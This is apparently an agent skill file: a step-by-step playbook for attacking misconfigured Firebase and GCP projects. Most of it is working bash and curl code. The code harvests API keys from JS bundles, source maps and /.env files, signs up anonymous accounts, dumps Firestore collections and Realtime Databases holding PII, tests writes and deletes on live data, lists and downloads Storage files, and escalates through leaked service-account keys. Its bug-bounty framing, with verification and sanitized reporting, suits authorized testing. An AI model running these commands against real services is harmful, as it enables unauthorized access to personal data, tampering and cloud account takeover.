---
name: firebase-hunting
description: "Hunt Firebase / Firestore / GCP exposure — Firebase API key discovery in JS bundles (AIzaSy...), anonymous auth via signUp, Firestore collection enumeration + read/write with anon key, Realtime Database unauthenticated read/write, Storage bucket listing, leaked service-account JSON → IAM enumeration. Use when a JS bundle, APK, or .env reveals a Firebase API key or the target uses firebaseio.com / firestore.googleapis.com."
capability_id: firebase-hunting
doc_id: firebase-hunting
category: cloud
vuln_class: idor
impact_tier: 1
sources:
  - recon-skills/redteam/hunt-firebase
  - recon-skills/recon/firebase-supabase-attack
tags: []
---

# Firebase Hunting — Firestore / RTDB / Storage / GCP SA-Key

Firebase is Google's BaaS platform. Developers embed the **API key** in the client
(required by the SDK), but often forget to lock down **Firestore Security Rules** or
**Realtime Database Rules**, leaving entire databases publicly readable and writable.
Confirmed critical findings on production apps: 204K WhatsApp conversations (Brendi),
64K user records (Visafy), 5 Firebase projects + 21 hardcoded credentials (Smart Fit).

---

## Crown Jewel Targets

| Finding | Severity |
|---------|----------|
| Firestore public read — anon key lists/dumps collections with PII | Critical |
| Firestore public write — anon key can create/delete documents | Critical |
| Realtime Database no-auth — `{project}.firebaseio.com/.json` returns full dump | Critical |
| Firebase Storage public list/download | High |
| Service Account JSON exposed → GCP IAM escalation | Critical |
| Open signUp — anyone creates accounts, gains JWT for Firestore/RTDB | High |
| API key only (no further access confirmed) | Low–Medium |

The API key (`AIzaSy...`) is **not a secret by design**; the vulnerability is the
missing rules, not the key itself. Do not report the key alone.

---

## Procedure

### Phase 1 — Discover the Firebase API Key

**Pattern:** `AIzaSy[0-9A-Za-z_-]{35}`

```bash
TARGET="target.com"

# Grep homepage + JS bundles
curl -sk "https://$TARGET" -o /tmp/index.html
grep -oP 'src="[^"]*\.js"' /tmp/index.html | cut -d'"' -f2 | while read js; do
  curl -sk "https://$TARGET$js" -o "/tmp/$(basename $js)"
done
grep -rPn 'AIza[0-9A-Za-z_-]{35}' /tmp/*.js /tmp/index.html 2>/dev/null
grep -rPn 'firebaseConfig|firebase\.initializeApp|authDomain|projectId' /tmp/*.js 2>/dev/null

# .env / config endpoints
curl -sk "https://$TARGET/.env"            | grep -i FIREBASE
curl -sk "https://$TARGET/.env.production" | grep -i FIREBASE
curl -sk "https://$TARGET/firebase.json"   | python3 -m json.tool 2>/dev/null
curl -sk "https://$TARGET/service-account.json" | python3 -m json.tool 2>/dev/null

# Source maps (bundlers often leave full key in sourcesContent)
curl -sk "https://$TARGET" | grep -oP 'sourceMappingURL=[^\"\s]+' | cut -d= -f2 | while read sm; do
  curl -sk "https://$TARGET/$sm" | python3 -c "
import sys, json, re
try:
    data = json.load(sys.stdin)
    for src in data.get('sourcesContent', []):
        if not src: continue
        for k in re.findall(r'AIza[0-9A-Za-z_-]{35}', src): print('KEY:', k)
        for p in re.findall(r'projectId[^:]*:[^\"]*\"([^\"]+)\"', src): print('PROJECT:', p)
except: pass
" 2>/dev/null
done
```

**Pitfall:** Minified bundles sometimes split the key across string literals — if
`AIzaSy` appears in the bundle but regex returns a short hit, extract 80+ chars of
context around the match to reconstruct the full key.

---

### Phase 2 — Firebase Reconnaissance

Once you have `API_KEY` and `PROJECT_ID` (from `authDomain: <PROJECT>.firebaseapp.com`):

```bash
API_KEY="AIzaSy..."
PROJECT="your-firebase-project-id"

# Firestore REST
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents?key=$API_KEY"

# Realtime Database (no-auth probe — no key needed)
curl -sk "https://$PROJECT.firebaseio.com/.json?print=pretty"

# Firebase Storage (two bucket naming conventions)
curl -sk "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o?key=$API_KEY"
curl -sk "https://storage.googleapis.com/storage/v1/b/$PROJECT.appspot.com/o"

# Firebase Hosting
curl -skI "https://$PROJECT.firebaseapp.com"
curl -skI "https://$PROJECT.web.app"
```

**Pitfall:** A Firebase project may exist in GCP but have no deployed Firebase
resources. Check Firestore, RTDB, Storage, and Hosting independently — each may
return different results.

---

### Phase 3 — Anonymous Auth → Firestore Collection Dump

```bash
# Step 1: obtain anonymous ID token
ANON_RESP=$(curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"returnSecureToken": true}')
ID_TOKEN=$(echo "$ANON_RESP" | python3 -c "import sys,json; print(json.load(sys.stdin).get('idToken',''))")

# Step 2: list all root collections (listCollectionIds)
curl -sk -X POST \
  "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents:listCollectionIds?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" \
  -H "Content-Type: application/json" -d '{}'

# Step 3: dump a specific collection
COLLECTION="users"  # replace with discovered collection name
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/$COLLECTION?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" | python3 -c "
import sys, json
d = json.load(sys.stdin)
docs = d.get('documents', [])
print(f'Documents: {len(docs)}')
for doc in docs[:10]:
    name = doc['name'].split('/')[-1]
    fields = list(doc.get('fields', {}).keys())
    print(f'  {name}: {fields}')
"

# Step 4: test write access (use a throwaway collection name)
curl -sk -X POST \
  "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/zzz_probe?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"fields": {"probe": {"stringValue": "rw_test"}}}'
# HTTP 200 = write confirmed → Critical
```

**Pitfall:** Firestore rules may allow reads but block writes (and vice versa). Test
each CRUD operation separately. Rate-limit large extractions (0.5–1 s between
requests).

---

### Phase 4 — Realtime Database (RTDB) Probe

```bash
# No auth — full dump if rules = { "rules": { ".read": true } }
curl -sk "https://$PROJECT.firebaseio.com/.json?print=pretty"

# With anon ID token
curl -sk "https://$PROJECT.firebaseio.com/.json?auth=$ID_TOKEN"

# Common paths to probe
for path in users messages config payments orders profiles; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://$PROJECT.firebaseio.com/$path.json")
  echo "$path → HTTP $code"
done

# Write probe (clean up immediately after confirmation)
curl -sk -X PUT "https://$PROJECT.firebaseio.com/zzz_probe.json" \
  -H "Content-Type: application/json" -d '{"probe":"rw_test"}'
curl -sk -X DELETE "https://$PROJECT.firebaseio.com/zzz_probe.json"
```

---

### Phase 5 — Firebase Storage Listing

```bash
# Default bucket: <project>.appspot.com
BUCKET="$PROJECT.appspot.com"

# Firebase Storage API
curl -sk "https://firebasestorage.googleapis.com/v0/b/$BUCKET/o?key=$API_KEY" | python3 -c "
import sys, json
d = json.load(sys.stdin)
items = d.get('items', [])
total_size = sum(int(i.get('size',0)) for i in items)
print(f'Files: {len(items)} ({total_size:,} bytes)')
for i in items[:10]:
    print(f'  {i[\"name\"]} ({int(i.get(\"size\",0)):,} bytes)')
"

# GCS public API (alternative — sometimes different ACLs)
curl -sk "https://storage.googleapis.com/storage/v1/b/$BUCKET/o" | python3 -c "
import sys, json
d = json.load(sys.stdin)
items = d.get('items', [])
print(f'Objects: {len(items)}')
for i in items[:10]: print(f'  {i[\"name\"]}')
"

# Download a specific file
FILE="path/to/file.pdf"
curl -sk "https://firebasestorage.googleapis.com/v0/b/$BUCKET/o/$(python3 -c \"import urllib.parse; print(urllib.parse.quote('$FILE',safe=''))\")?alt=media&key=$API_KEY" \
  -o /tmp/firebase_download
```

---

### Phase 6 — Open Email/Password SignUp

```bash
# Test if anyone can register an account
curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"probe-$(date +%s)@example.com\",\"password\":\"Probe123!\",\"returnSecureToken\":true}"
# idToken in response = signup open → High

# Check which auth providers are enabled
curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=$API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"identifier":"test@test.com","continueUri":"http://localhost"}'
# allSignInMethods shows: password, google.com, anonymous, etc.
```

**Pitfall:** Some apps require email verification before the JWT grants Firestore
access. Check if the app auto-confirms emails (many dev/staging instances do).

---

### Phase 7 — Service Account JSON → GCP IAM Escalation

If a `service-account.json` (type: `service_account`) is found in `.env`, leaked
repo, or exposed endpoint:

```bash
# Activate with gcloud
gcloud auth activate-service-account --key-file=sa-key.json

# Enumerate accessible resources
PROJECT_ID=$(python3 -c "import json; print(json.load(open('sa-key.json'))['project_id'])")
gcloud projects get-iam-policy $PROJECT_ID
gcloud iam service-accounts list
gcloud firestore databases list
gcloud storage buckets list
gcloud functions list
gcloud run services list

# Use OAuth token for REST API
OAUTH_TOKEN=$(gcloud auth print-access-token)
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT_ID/databases/(default)/documents" \
  -H "Authorization: Bearer $OAUTH_TOKEN"

# IAM policy via REST
curl -sk -X POST \
  "https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID:getIamPolicy" \
  -H "Authorization: Bearer $OAUTH_TOKEN" \
  -H "Content-Type: application/json" -d '{}'
```

---

## Attack Chains

**Chain A — API Key in JS → Anon Auth → Firestore Dump (most common)**
```
JS bundle contains AIzaSy... →
POST accounts:signUp (returnSecureToken) → ID token →
GET Firestore documents?key=API_KEY (Authorization: Bearer ID_TOKEN) →
List all collections → dump PII → Data breach (Critical)
```

**Chain B — API Key → Open Email SignUp → Write Access**
```
Firebase config in JS →
Email/password signUp open (no verification) →
Create attacker account →
Write/delete Firestore documents → Data integrity (Critical)
```

**Chain C — SA Key Leak → Full GCP Access**
```
service-account.json in .env or leaked repo →
gcloud auth activate-service-account →
Get IAM policy → list all GCP resources →
Export Firestore, access Storage, invoke Cloud Functions (Critical)
```

---

## Pitfalls

1. **API key is public by design.** The vulnerability is the *rules*, not the key.
   Do not report `AIzaSy...` exposure alone — you must demonstrate what the key
   unlocks (read/write data, Storage listing, open signup).
2. **Truncated keys in minified bundles.** Regex hit on `AIzaSy` may be a partial
   match split across string concatenations. Extract full surrounding context.
3. **Firebase project ≠ deployed services.** A project ID in GCP may have no
   Firestore, RTDB, or Storage deployed. Probe each service endpoint independently.
4. **Rules may differ per collection.** Firestore rules can allow reads on one
   collection and block another. Test every discovered collection name.
5. **Auth signup may require email confirmation.** A returned `idToken` means signup
   works even if the email isn't confirmed; many apps skip verification in practice.
6. **Rate limiting.** Firestore REST API throttles aggressive enumeration. Use 0.5–1 s
   delays between requests for large dumps to avoid 429s.

---

## Verification

Before reporting, each claim must be independently confirmed:

- **Firestore public read:** Dump at least one document without an `Authorization`
  header (or with only an anonymous token obtained via no-credential signUp).
- **Firestore public write:** Confirm HTTP 200 on a POST/PATCH to a test document;
  delete the test document immediately after.
- **RTDB no-auth:** `{project}.firebaseio.com/.json` returns data with no auth parameter.
- **Storage listing:** The Storage API returns an `items` array with real file names
  and sizes using only the public API key.
- **Open signUp:** Response contains `idToken`; record the request/response pair.
- **SA Key:** Screenshot `gcloud iam service-accounts list` or REST IAM policy response.
- In all cases: capture collection/table names, document/row counts, and a sanitized
  sample of the most sensitive field types (email, phone, PII category) — not raw PII.
